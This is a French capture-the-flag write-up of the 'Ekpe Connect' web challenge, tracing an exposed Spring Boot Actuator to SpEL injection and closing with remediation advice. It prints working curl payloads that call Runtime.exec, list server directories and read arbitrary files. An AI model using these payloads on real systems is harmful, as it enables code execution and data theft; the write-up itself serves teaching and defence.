---
title: "IPNET CYBER BATTLE 2026 : Ekpe Connect (Web)"
description: "Un Spring Boot Actuator laisse grand ouvert menant a une injection SpEL et a la lecture arbitraire de fichiers. De robots.txt au flag, pas a pas."
date: 2026-08-24 10:00:00 +0000
categories: [Writeups, IPNET CYBER BATTLE 2026]
hidden: true
tags: [ctf, ipnet-cyber-battle, web, spring-boot, spel, rce, actuator]
image:
  path: /assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-01.png
  alt: La page d'accueil de la plateforme Ekpe Connect
---

Voici le premier des writeups que j'ai eu le temps de finir pour les challenges de l'IPNET CYBER BATTLE 2026. C'est un challenge web qui enchaîne une mauvaise configuration classique jusqu'à l'exécution de code sur le serveur.

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | IPNET CYBER BATTLE 2026 |
| **Catégorie** | Web |
| **Flag** | `IPNET{qu0t4s_gl1dji_p4s_s4ndb0x3s}` |
| **Connexion** | `http://challenge.ipnetcyberbattle.net:4002` |
| **Auteur du challenge** | p0w3r0ff |
| **Résolu par** | **5KY11D01** |

---

## Énoncé du challenge

> Le comité traditionnel de Glidji vient de mettre en ligne EkpeConnect, une plateforme interne pour les festivités d'Epe-Ekpe : inscription des délégations de quartiers et organisation des contributions.
>
> Le comité affirme que les données confidentielles restent réservées aux membres autorisés. On te demande d'en vérifier l'accès.
>
> Format du flag : `IPNET{...}`

---

## Étape 1 : premier coup d'oeil sur le site

Dans un premier temps, on ouvre le site dans le navigateur pour voir à quoi il ressemble.

![La page d'accueil de la plateforme Ekpe Connect](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-01.png){: .shadow .rounded-10 }

C'est une plateforme des délégations de Glidji : elle sert à l'inscription des quartiers, au suivi des délégués et à l'organisation des contributions pour la saison.

Avant de cliquer sur quoi que ce soit dans l'interface, il y a une poignée de fichiers et d'endroits standards que presque tous les sites ont, et qui coûtent zéro effort à vérifier avec une simple requête GET.

**1. `robots.txt`**

C'est un fichier que les sites utilisent pour dire aux moteurs de recherche de ne pas indexer certaines pages. Sauf que pour faire ça, le site doit lister les chemins qu'il veut cacher. Résultat : c'est souvent une fuite d'information involontaire, le site te dit littéralement "voici les trucs sensibles, ne les regarde pas". `curl` est un outil en ligne de commande qui envoie et reçoit des données via des protocoles réseau comme HTTP et HTTPS, donc une requête suffit.

```bash
curl http://cible.com/robots.txt
```

**2. Les pages d'erreur par défaut**

Regarder le code source de la page (Ctrl+U) et les requêtes réseau qu'elle fait en arrière-plan (onglet Network, F12) révèle souvent des appels API cachés.

**3. Les frameworks connus**

Si des indices (en-têtes HTTP, chemins d'erreur, structure) pointent vers un framework connu (Spring Boot, Django, Laravel), ce framework a souvent des endpoints standards qu'on peut essayer.

On commence donc par `robots.txt`. Ça peut se faire de deux manières. Soit avec `curl` :

![robots.txt récupéré avec curl](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-02.png){: .shadow .rounded-10 }

Soit directement dans le navigateur en visitant `http://challenge.ipnetcyberbattle.net:4002/robots.txt` :

![robots.txt dans le navigateur](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-03.png){: .shadow .rounded-10 }

Les deux donnent la même chose, et c'est déjà intéressant :

```text
User-agent: *
Disallow: /actuator
Disallow: /api/quota
```

- **`/actuator`** est un nom très spécifique. Il n'existe quasiment que dans un contexte : **Spring Boot**, un framework Java côté backend. Donc cette application web tourne très probablement sur du Java.
- **`/api/quota`** est moins évident, mais ça sent l'endpoint métier custom plutôt qu'un standard de framework. On y reviendra une fois qu'on aura des munitions.

## Étape 2 : Spring Boot Actuator, grand ouvert

Actuator est un module optionnel qu'on peut ajouter à une app Spring Boot pour avoir des outils de monitoring et d'administration intégrés. Quand l'app tourne en production, on veut pouvoir vérifier "est-elle en bonne santé ?", "quelle est sa config ?", "quelles requêtes reçoit-elle ?" sans se connecter au serveur directement.

Pour ça, Actuator expose une série d'endpoints HTTP. Exemples classiques :

| Endpoint | Ce qu'il montre |
|:---|:---|
| `/actuator/health` | L'app est-elle vivante ? (souvent inoffensif) |
| `/actuator/info` | Infos générales sur l'app (souvent inoffensif) |
| `/actuator/env` | **Toutes les variables d'environnement et propriétés de config** |
| `/actuator/beans` | La liste des objets internes que Spring gère |
| `/actuator/mappings` | Toutes les routes que l'app expose |
| `/actuator/heapdump` | Un dump complet de la mémoire de l'app |

En théorie, ces endpoints devraient être protégés par une authentification, ou désactivés en production. Mais énormément de devs oublient de les sécuriser, ou les laissent en config par défaut pendant le développement, et ça part comme ça en prod. Si `/actuator/env` est accessible **sans mot de passe**, n'importe qui peut lire des mots de passe de base de données, des clés d'API, des secrets internes, et des notes de config que les devs pensaient privées.

On va donc visiter `/actuator` :

![La liste des endpoints Actuator](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-04.png){: .shadow .rounded-10 }

On remarque une liste de liens disponibles, et le plus important ici, c'est **`env`**, le plus juteux. Un détail important : le fait que `env` apparaisse veut dire que les devs ont explicitement élargi l'exposition d'Actuator. S'ils l'avaient sécurisé, il ne serait pas visible ici.

On clique sur le lien `/actuator/env` :

![La sortie de l'endpoint env](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-05.png){: .shadow .rounded-10 }

On fait maintenant une recherche sur la page (Ctrl+F) et on cherche **`ekpeconnect`**, parce que c'est le nom du projet, donc les propriétés custom des devs vont probablement commencer par ce préfixe (une convention très courante en Spring Boot : `nomapp.propriete`).

![Recherche de ekpeconnect dans env](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-06.png){: .shadow .rounded-10 }

Le nom du projet apparaît quatre fois. En analysant ces quatre résultats, les derniers nous donnent quelque chose d'exploitable :

![La note interne dans env](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-07.png){: .shadow .rounded-10 }

```text
ekpeconnect.internal-note = "Module de calcul des quotas (api/quota/formula) encore en beta,
ne pas exposer publiquement avant l'ajout du sandboxing SpEL."
```

- **"Module de calcul des quotas (api/quota/formula)"** donne l'URL exacte de l'endpoint vulnérable, qu'on avait déjà en partie deviné via `robots.txt` (`/api/quota`).
- **"encore en beta"** se traduit par : pas fini, pas sécurisé.
- **"sandboxing SpEL"** est LE mot-clé technique. Ça dit que l'endpoint évalue du **SpEL (Spring Expression Language)**, et que ce n'est pas encore sandboxé, c'est-à-dire pas restreint. En clair : "on sait que c'est dangereux mais on n'a pas encore mis les garde-fous."

## Étape 3 : c'est quoi SpEL, concrètement ?

Spring Expression Language est un mini-langage d'expression intégré à Spring. Normalement, ça sert à des choses inoffensives, comme définir dynamiquement une valeur de config.

Le problème : si une application prend une **entrée utilisateur** et l'évalue *directement* comme une expression SpEL, sans restriction, alors on ne fait pas juste du calcul. SpEL a accès à **tout le runtime Java** : on peut appeler des méthodes statiques, manipuler des fichiers, exécuter du code arbitraire. C'est l'équivalent Java de ce que serait `eval()` en Python ou JS avec l'input utilisateur brut, donc une faille d'**injection de code**.

On envoie d'abord une simple requête GET à l'endpoint :

![L'erreur 405 sur l'endpoint formula](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-08.png){: .shadow .rounded-10 }

```text
status = 405
type = Method Not Allowed
```

- `status=405` est un code HTTP précis. Ça ne veut PAS dire "cette page n'existe pas" (ça, c'est 404). Ça veut dire **"cette page existe, mais tu utilises la mauvaise méthode HTTP pour y accéder."**
- Les méthodes les plus courantes : **GET** = "donne-moi des infos" (ce que fait le navigateur par défaut), **POST** = "voici des données, traite-les" (utilisé pour les formulaires et les envois de données).

Un GET simple ne transporte pas facilement de données complexes (juste l'URL). L'endpoint `/api/quota/formula` a besoin de recevoir une **formule**, donc il attend un **POST** avec un corps de requête (le JSON contenant la formule). C'est cohérent avec la note des devs : "calcul des quotas", tu dois lui *envoyer* quelque chose à calculer.

Comme le navigateur ne sait pas faire facilement de POST avec un JSON custom, on passe au terminal et on utilise `curl`. On envoie un POST avec un corps JSON contenant le champ `formula`, réglé sur une expression toute simple pour commencer : `1+1`. L'idée : si le serveur répond `2` (le résultat calculé, pas le texte `1+1`), on aura la preuve que le champ est **évalué**, pas juste affiché.

```bash
curl -X POST http://challenge.ipnetcyberbattle.net:4002/api/quota/formula \
  -H "Content-Type: application/json" \
  -d '{"formula": "1+1"}'
```

- `-X POST` force la méthode HTTP à POST.
- `-H "Content-Type: application/json"` dit au serveur "ce que je t'envoie, c'est du JSON".
- `-d '{...}'` est le corps de la requête.

![Le serveur renvoie 2 pour 1+1](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-09.png){: .shadow .rounded-10 }

**C'est confirmé : le serveur a évalué `1+1` et retourné `2`.** Il n'a pas renvoyé le texte qu'on avait envoyé, il l'a calculé. C'est la preuve que le champ `formula` passe par un évaluateur d'expression (SpEL, comme prévu par la note), pas juste stocké tel quel.

## Étape 4 : prouver que ce n'est pas juste une calculette

Le fait que ça calcule `1+1` pourrait techniquement être un simple parseur mathématique limité. Ce qu'on veut prouver maintenant, c'est que SpEL nous donne accès à **du vrai code Java**, pas juste des opérations `+ - * /`.

```bash
curl -X POST http://challenge.ipnetcyberbattle.net:4002/api/quota/formula \
  -H "Content-Type: application/json" \
  -d '{"formula": "T(java.lang.System).getProperty(\"user.name\")"}'
```

Décomposons l'expression SpEL `T(java.lang.System).getProperty("user.name")` :

- **`T(java.lang.System)`** : l'opérateur `T(...)` en SpEL veut dire "Type". Il référence une classe Java complète par son nom entier. `java.lang.System` existe dans tout programme Java et donne accès aux infos du runtime.
- **`.getProperty("user.name")`** : une fois qu'on a la classe `System`, on appelle sa méthode statique `getProperty(...)`, qui lit des propriétés système. `"user.name"` contient le nom de l'utilisateur système qui exécute le processus Java.

![Le serveur renvoie l'utilisateur spring](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-10.png){: .shadow .rounded-10 }

```json
{"formula":"T(java.lang.System).getProperty(\"user.name\")","result":"spring"}
```

**`result: "spring"`** est exactement l'utilisateur système qu'on avait repéré dans `/actuator/env`. Ça confirme deux choses à la fois :

1. Le serveur exécute vraiment notre expression SpEL, pas juste une évaluation mathématique basique.
2. Il a **accès complet au runtime Java** : on vient d'appeler une vraie méthode statique de la JVM et de récupérer une info système réelle.

C'est une **RCE (Remote Code Execution)** : un attaquant distant (nous, dans ce contexte contrôlé) peut faire exécuter du code arbitraire par le serveur. Si on peut appeler `System.getProperty()`, on peut appeler *n'importe quelle autre classe Java* de la même façon avec `T(...)`, y compris des classes qui donnent accès au système de fichiers, à l'exécution de commandes système (`Runtime`), ou au réseau.

## Étape 5 : le réflexe classique, et pourquoi il échoue

Avec ce genre d'accès en Java, le réflexe instinctif est d'essayer d'exécuter une **commande système**, comme si on ouvrait un terminal sur le serveur distant. En Java, ça se fait via la classe `Runtime`.

```bash
curl -X POST http://challenge.ipnetcyberbattle.net:4002/api/quota/formula \
  -H "Content-Type: application/json" \
  -d '{"formula": "T(java.lang.Runtime).getRuntime().exec(\"id\")"}'
```

![La tentative Runtime exec renvoie un handle de Process](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-11.png){: .shadow .rounded-10 }

```json
{"formula":"...exec(\"id\")","result":"Process[pid=89698, exitValue=\"not exited\"]"}
```

**Ça n'a pas échoué, mais ça ne nous dit pas grand-chose non plus.**

- `Runtime.exec("id")` a bien été **lancé**, un vrai process a démarré (`pid=89698`).
- Mais `exitValue="not exited"` veut dire que Java a immédiatement renvoyé un objet `Process` (la poignée vers le process lancé) **sans attendre qu'il finisse et sans capturer sa sortie**.

En Java, `Runtime.exec()` est **asynchrone** : il lance juste le process et rend la main. Pour voir le résultat de `id`, il faudrait attendre le process (`process.waitFor()`) et lire son flux de sortie (`process.getInputStream()`). Notre expression SpEL d'une seule ligne ne peut pas enchaîner ces étapes facilement. Et même si on y arrivait, on n'a aucune preuve que la commande `id` existe dans ce container minimal.

**Ce test est non concluant.** Le process Java a été "lancé" au sens process-management, mais on n'a aucune sortie exploitable.

## Étape 6 : changement de stratégie, accès natif aux fichiers

Notre objectif est le flag, qui est très probablement un fichier posé quelque part dans le système de fichiers du container, le plus souvent `flag.txt`.

Au lieu de lancer une *commande shell* pour lire un fichier (`cat flag.txt`), on utilise les classes Java qui le font **nativement, sans passer par un shell du tout** :

- **`java.io.File`** : représente un fichier ou dossier, permet de lister le contenu d'un répertoire (`listFiles()`).
- **`java.nio.file.Files`** : API moderne pour lire et écrire des fichiers, notamment `readAllBytes()`.
- **`java.nio.file.Paths`** : construit un objet chemin à partir d'une chaîne.

Ces classes ne passent jamais par un shell, elles font des appels système directs gérés par la JVM. Donc même dans un container ultra-minimal sans `/bin/sh`, elles fonctionnent parfaitement.

### Étape 6.1 : lister le dossier de l'appli

On sait grâce à `/actuator/env` que l'appli tourne dans `/app` (`PWD: "/app"`, `java.class.path: /app/app.jar`). Listons-le :

```bash
curl -X POST http://challenge.ipnetcyberbattle.net:4002/api/quota/formula \
  -H "Content-Type: application/json" \
  -d '{"formula": "T(java.util.Arrays).toString(new java.io.File(\"/app\").listFiles())"}'
```

- `new java.io.File("/app")` crée un objet représentant le dossier `/app`.
- `.listFiles()` renvoie la liste des fichiers et dossiers à l'intérieur (un tableau).
- `T(java.util.Arrays).toString(...)` convertit le tableau en texte lisible (un tableau Java affiché directement donnerait un truc illisible comme `[Ljava.io.File;@1a2b3c`).

![Le listing de /app](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-12.png){: .shadow .rounded-10 }

![flag.txt surligné dans le listing](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-13.png){: .shadow .rounded-10 }

```json
"result": "[/app/flag.txt, /app/app.jar, /app/entrypoint.sh]"
```

**Trois fichiers dans `/app`, et le premier est exactement ce qu'on cherchait : `/app/flag.txt`.**

- `/app/app.jar` : l'exécutable de l'application elle-même (celui référencé dans `java.class.path`).
- `/app/entrypoint.sh` : un script de démarrage du container. Sa présence est un peu ironique : ça veut dire qu'il y a bien eu un shell disponible au build ou au démarrage, mais probablement pas conservé dans l'image runtime finale, ce qui explique pourquoi `Runtime.exec()` n'a rien pu exécuter tout à l'heure.
- `/app/flag.txt` : notre cible.

### Étape 6.2 : lire le fichier

```bash
curl -X POST http://challenge.ipnetcyberbattle.net:4002/api/quota/formula \
  -H "Content-Type: application/json" \
  -d '{"formula": "new String(T(java.nio.file.Files).readAllBytes(T(java.nio.file.Paths).get(\"/app/flag.txt\")))"}'
```

Décomposons l'expression de l'intérieur vers l'extérieur :

- **`T(java.nio.file.Paths).get("/app/flag.txt")`** : transforme la chaîne en objet `Path`.
- **`T(java.nio.file.Files).readAllBytes(...)`** : lit tout le contenu du fichier sous forme de tableau d'octets bruts.
- **`new String(...)`** : convertit ces octets bruts en texte lisible.

Donc l'expression complète se lit : *"prends le chemin `/app/flag.txt`, lis tous ses octets, convertis-les en texte lisible."*

![Le flag est lu](/assets/img/posts/ipnet-cyber-battle-2026/ekpe-connect-14.png){: .shadow .rounded-10 }

Et le flag se fait voir :

```text
IPNET{qu0t4s_gl1dji_p4s_s4ndb0x3s}
```

## En somme : une chaîne de mauvaises configurations

```text
Couche 1 : robots.txt révèle des chemins sensibles
    (au lieu de les protéger, les devs ont juste demandé aux robots de ne pas les indexer)
Couche 2 : Actuator /env exposé sans authentification
    (censé être protégé en prod, laissé ouvert)
Couche 3 : Actuator /env révèle une note de dev en clair
    (les devs n'auraient jamais dû laisser un commentaire aussi explicite dans une config accessible)
Couche 4 : l'endpoint quota/formula évalue du SpEL sans sandbox
    (la vraie vulnérabilité technique : du code utilisateur exécuté sans restriction)
Couche 5 : pas de shell dans le container
    (une bonne pratique de sécurité, mais contournable via l'API Java directe)
Résultat : lecture arbitraire de fichiers, flag.txt accessible
```

Chaque couche, prise individuellement, est une mauvaise pratique classique et réelle qu'on retrouve dans du code de production, pas juste dans des CTF :

- Actuator laissé grand ouvert est très courant en vrai, dans le top des misconfigs Spring Boot.
- L'injection SpEL est une vraie classe de vulnérabilité (CWE-917), derrière de vrais CVE critiques (par exemple Spring Cloud Function en 2022).
- Un container sans shell est une bonne pratique de durcissement, mais elle réduit le risque sans l'éliminer si la vraie faille (l'injection de code) reste ouverte.

### Le point le plus important

Le "cachage" du flag reposait entièrement sur l'hypothèse que **personne ne pourrait exécuter de code arbitraire sur le serveur**. Dès que cette hypothèse tombe (l'injection SpEL), toutes les protections en aval (pas de shell, pas d'endpoint public pour le fichier) deviennent des obstacles à contourner plutôt que des murs infranchissables, parce qu'avec du code Java pur, on a accès à tout ce que l'application elle-même peut voir, y compris son propre système de fichiers.

### Comment la prévenir

Dans une vraie chaîne de vulnérabilités comme celle-ci, il faut patcher chaque couche indépendamment (défense en profondeur), mais s'il ne fallait en corriger qu'une seule en priorité absolue, ce serait l'**injection SpEL** : c'est elle qui transforme une simple fuite d'info (Actuator mal configuré) en une compromission totale (exécution de code arbitraire, lecture de fichiers).

La faille critique est l'endpoint `/api/quota/formula`, qui évalue une expression SpEL fournie par l'utilisateur avec un contexte complet. Il faut soit remplacer SpEL par une vraie librairie de calcul mathématique restreinte (sans accès aux classes Java), soit, si SpEL doit être conservé, passer à un `SimpleEvaluationContext` qui désactive l'accès aux types (`T(...)`), l'instanciation d'objets (`new`) et les appels de méthodes arbitraires, combiné à une validation stricte de l'input (chiffres et opérateurs mathématiques uniquement). En parallèle, désactiver l'exposition publique d'Actuator au-delà du strict `health`, désactiver `show-values=always`, et déplacer les endpoints d'admin qui doivent rester accessibles sur un port séparé protégé par authentification. Enfin, retirer du `robots.txt` toute référence à des chemins réellement sensibles, et s'assurer qu'aucune note interne, secret ou commentaire sensible ne traîne dans des fichiers de configuration susceptibles d'être exposés en production.

Challenge résolu par **5KY11D01**.
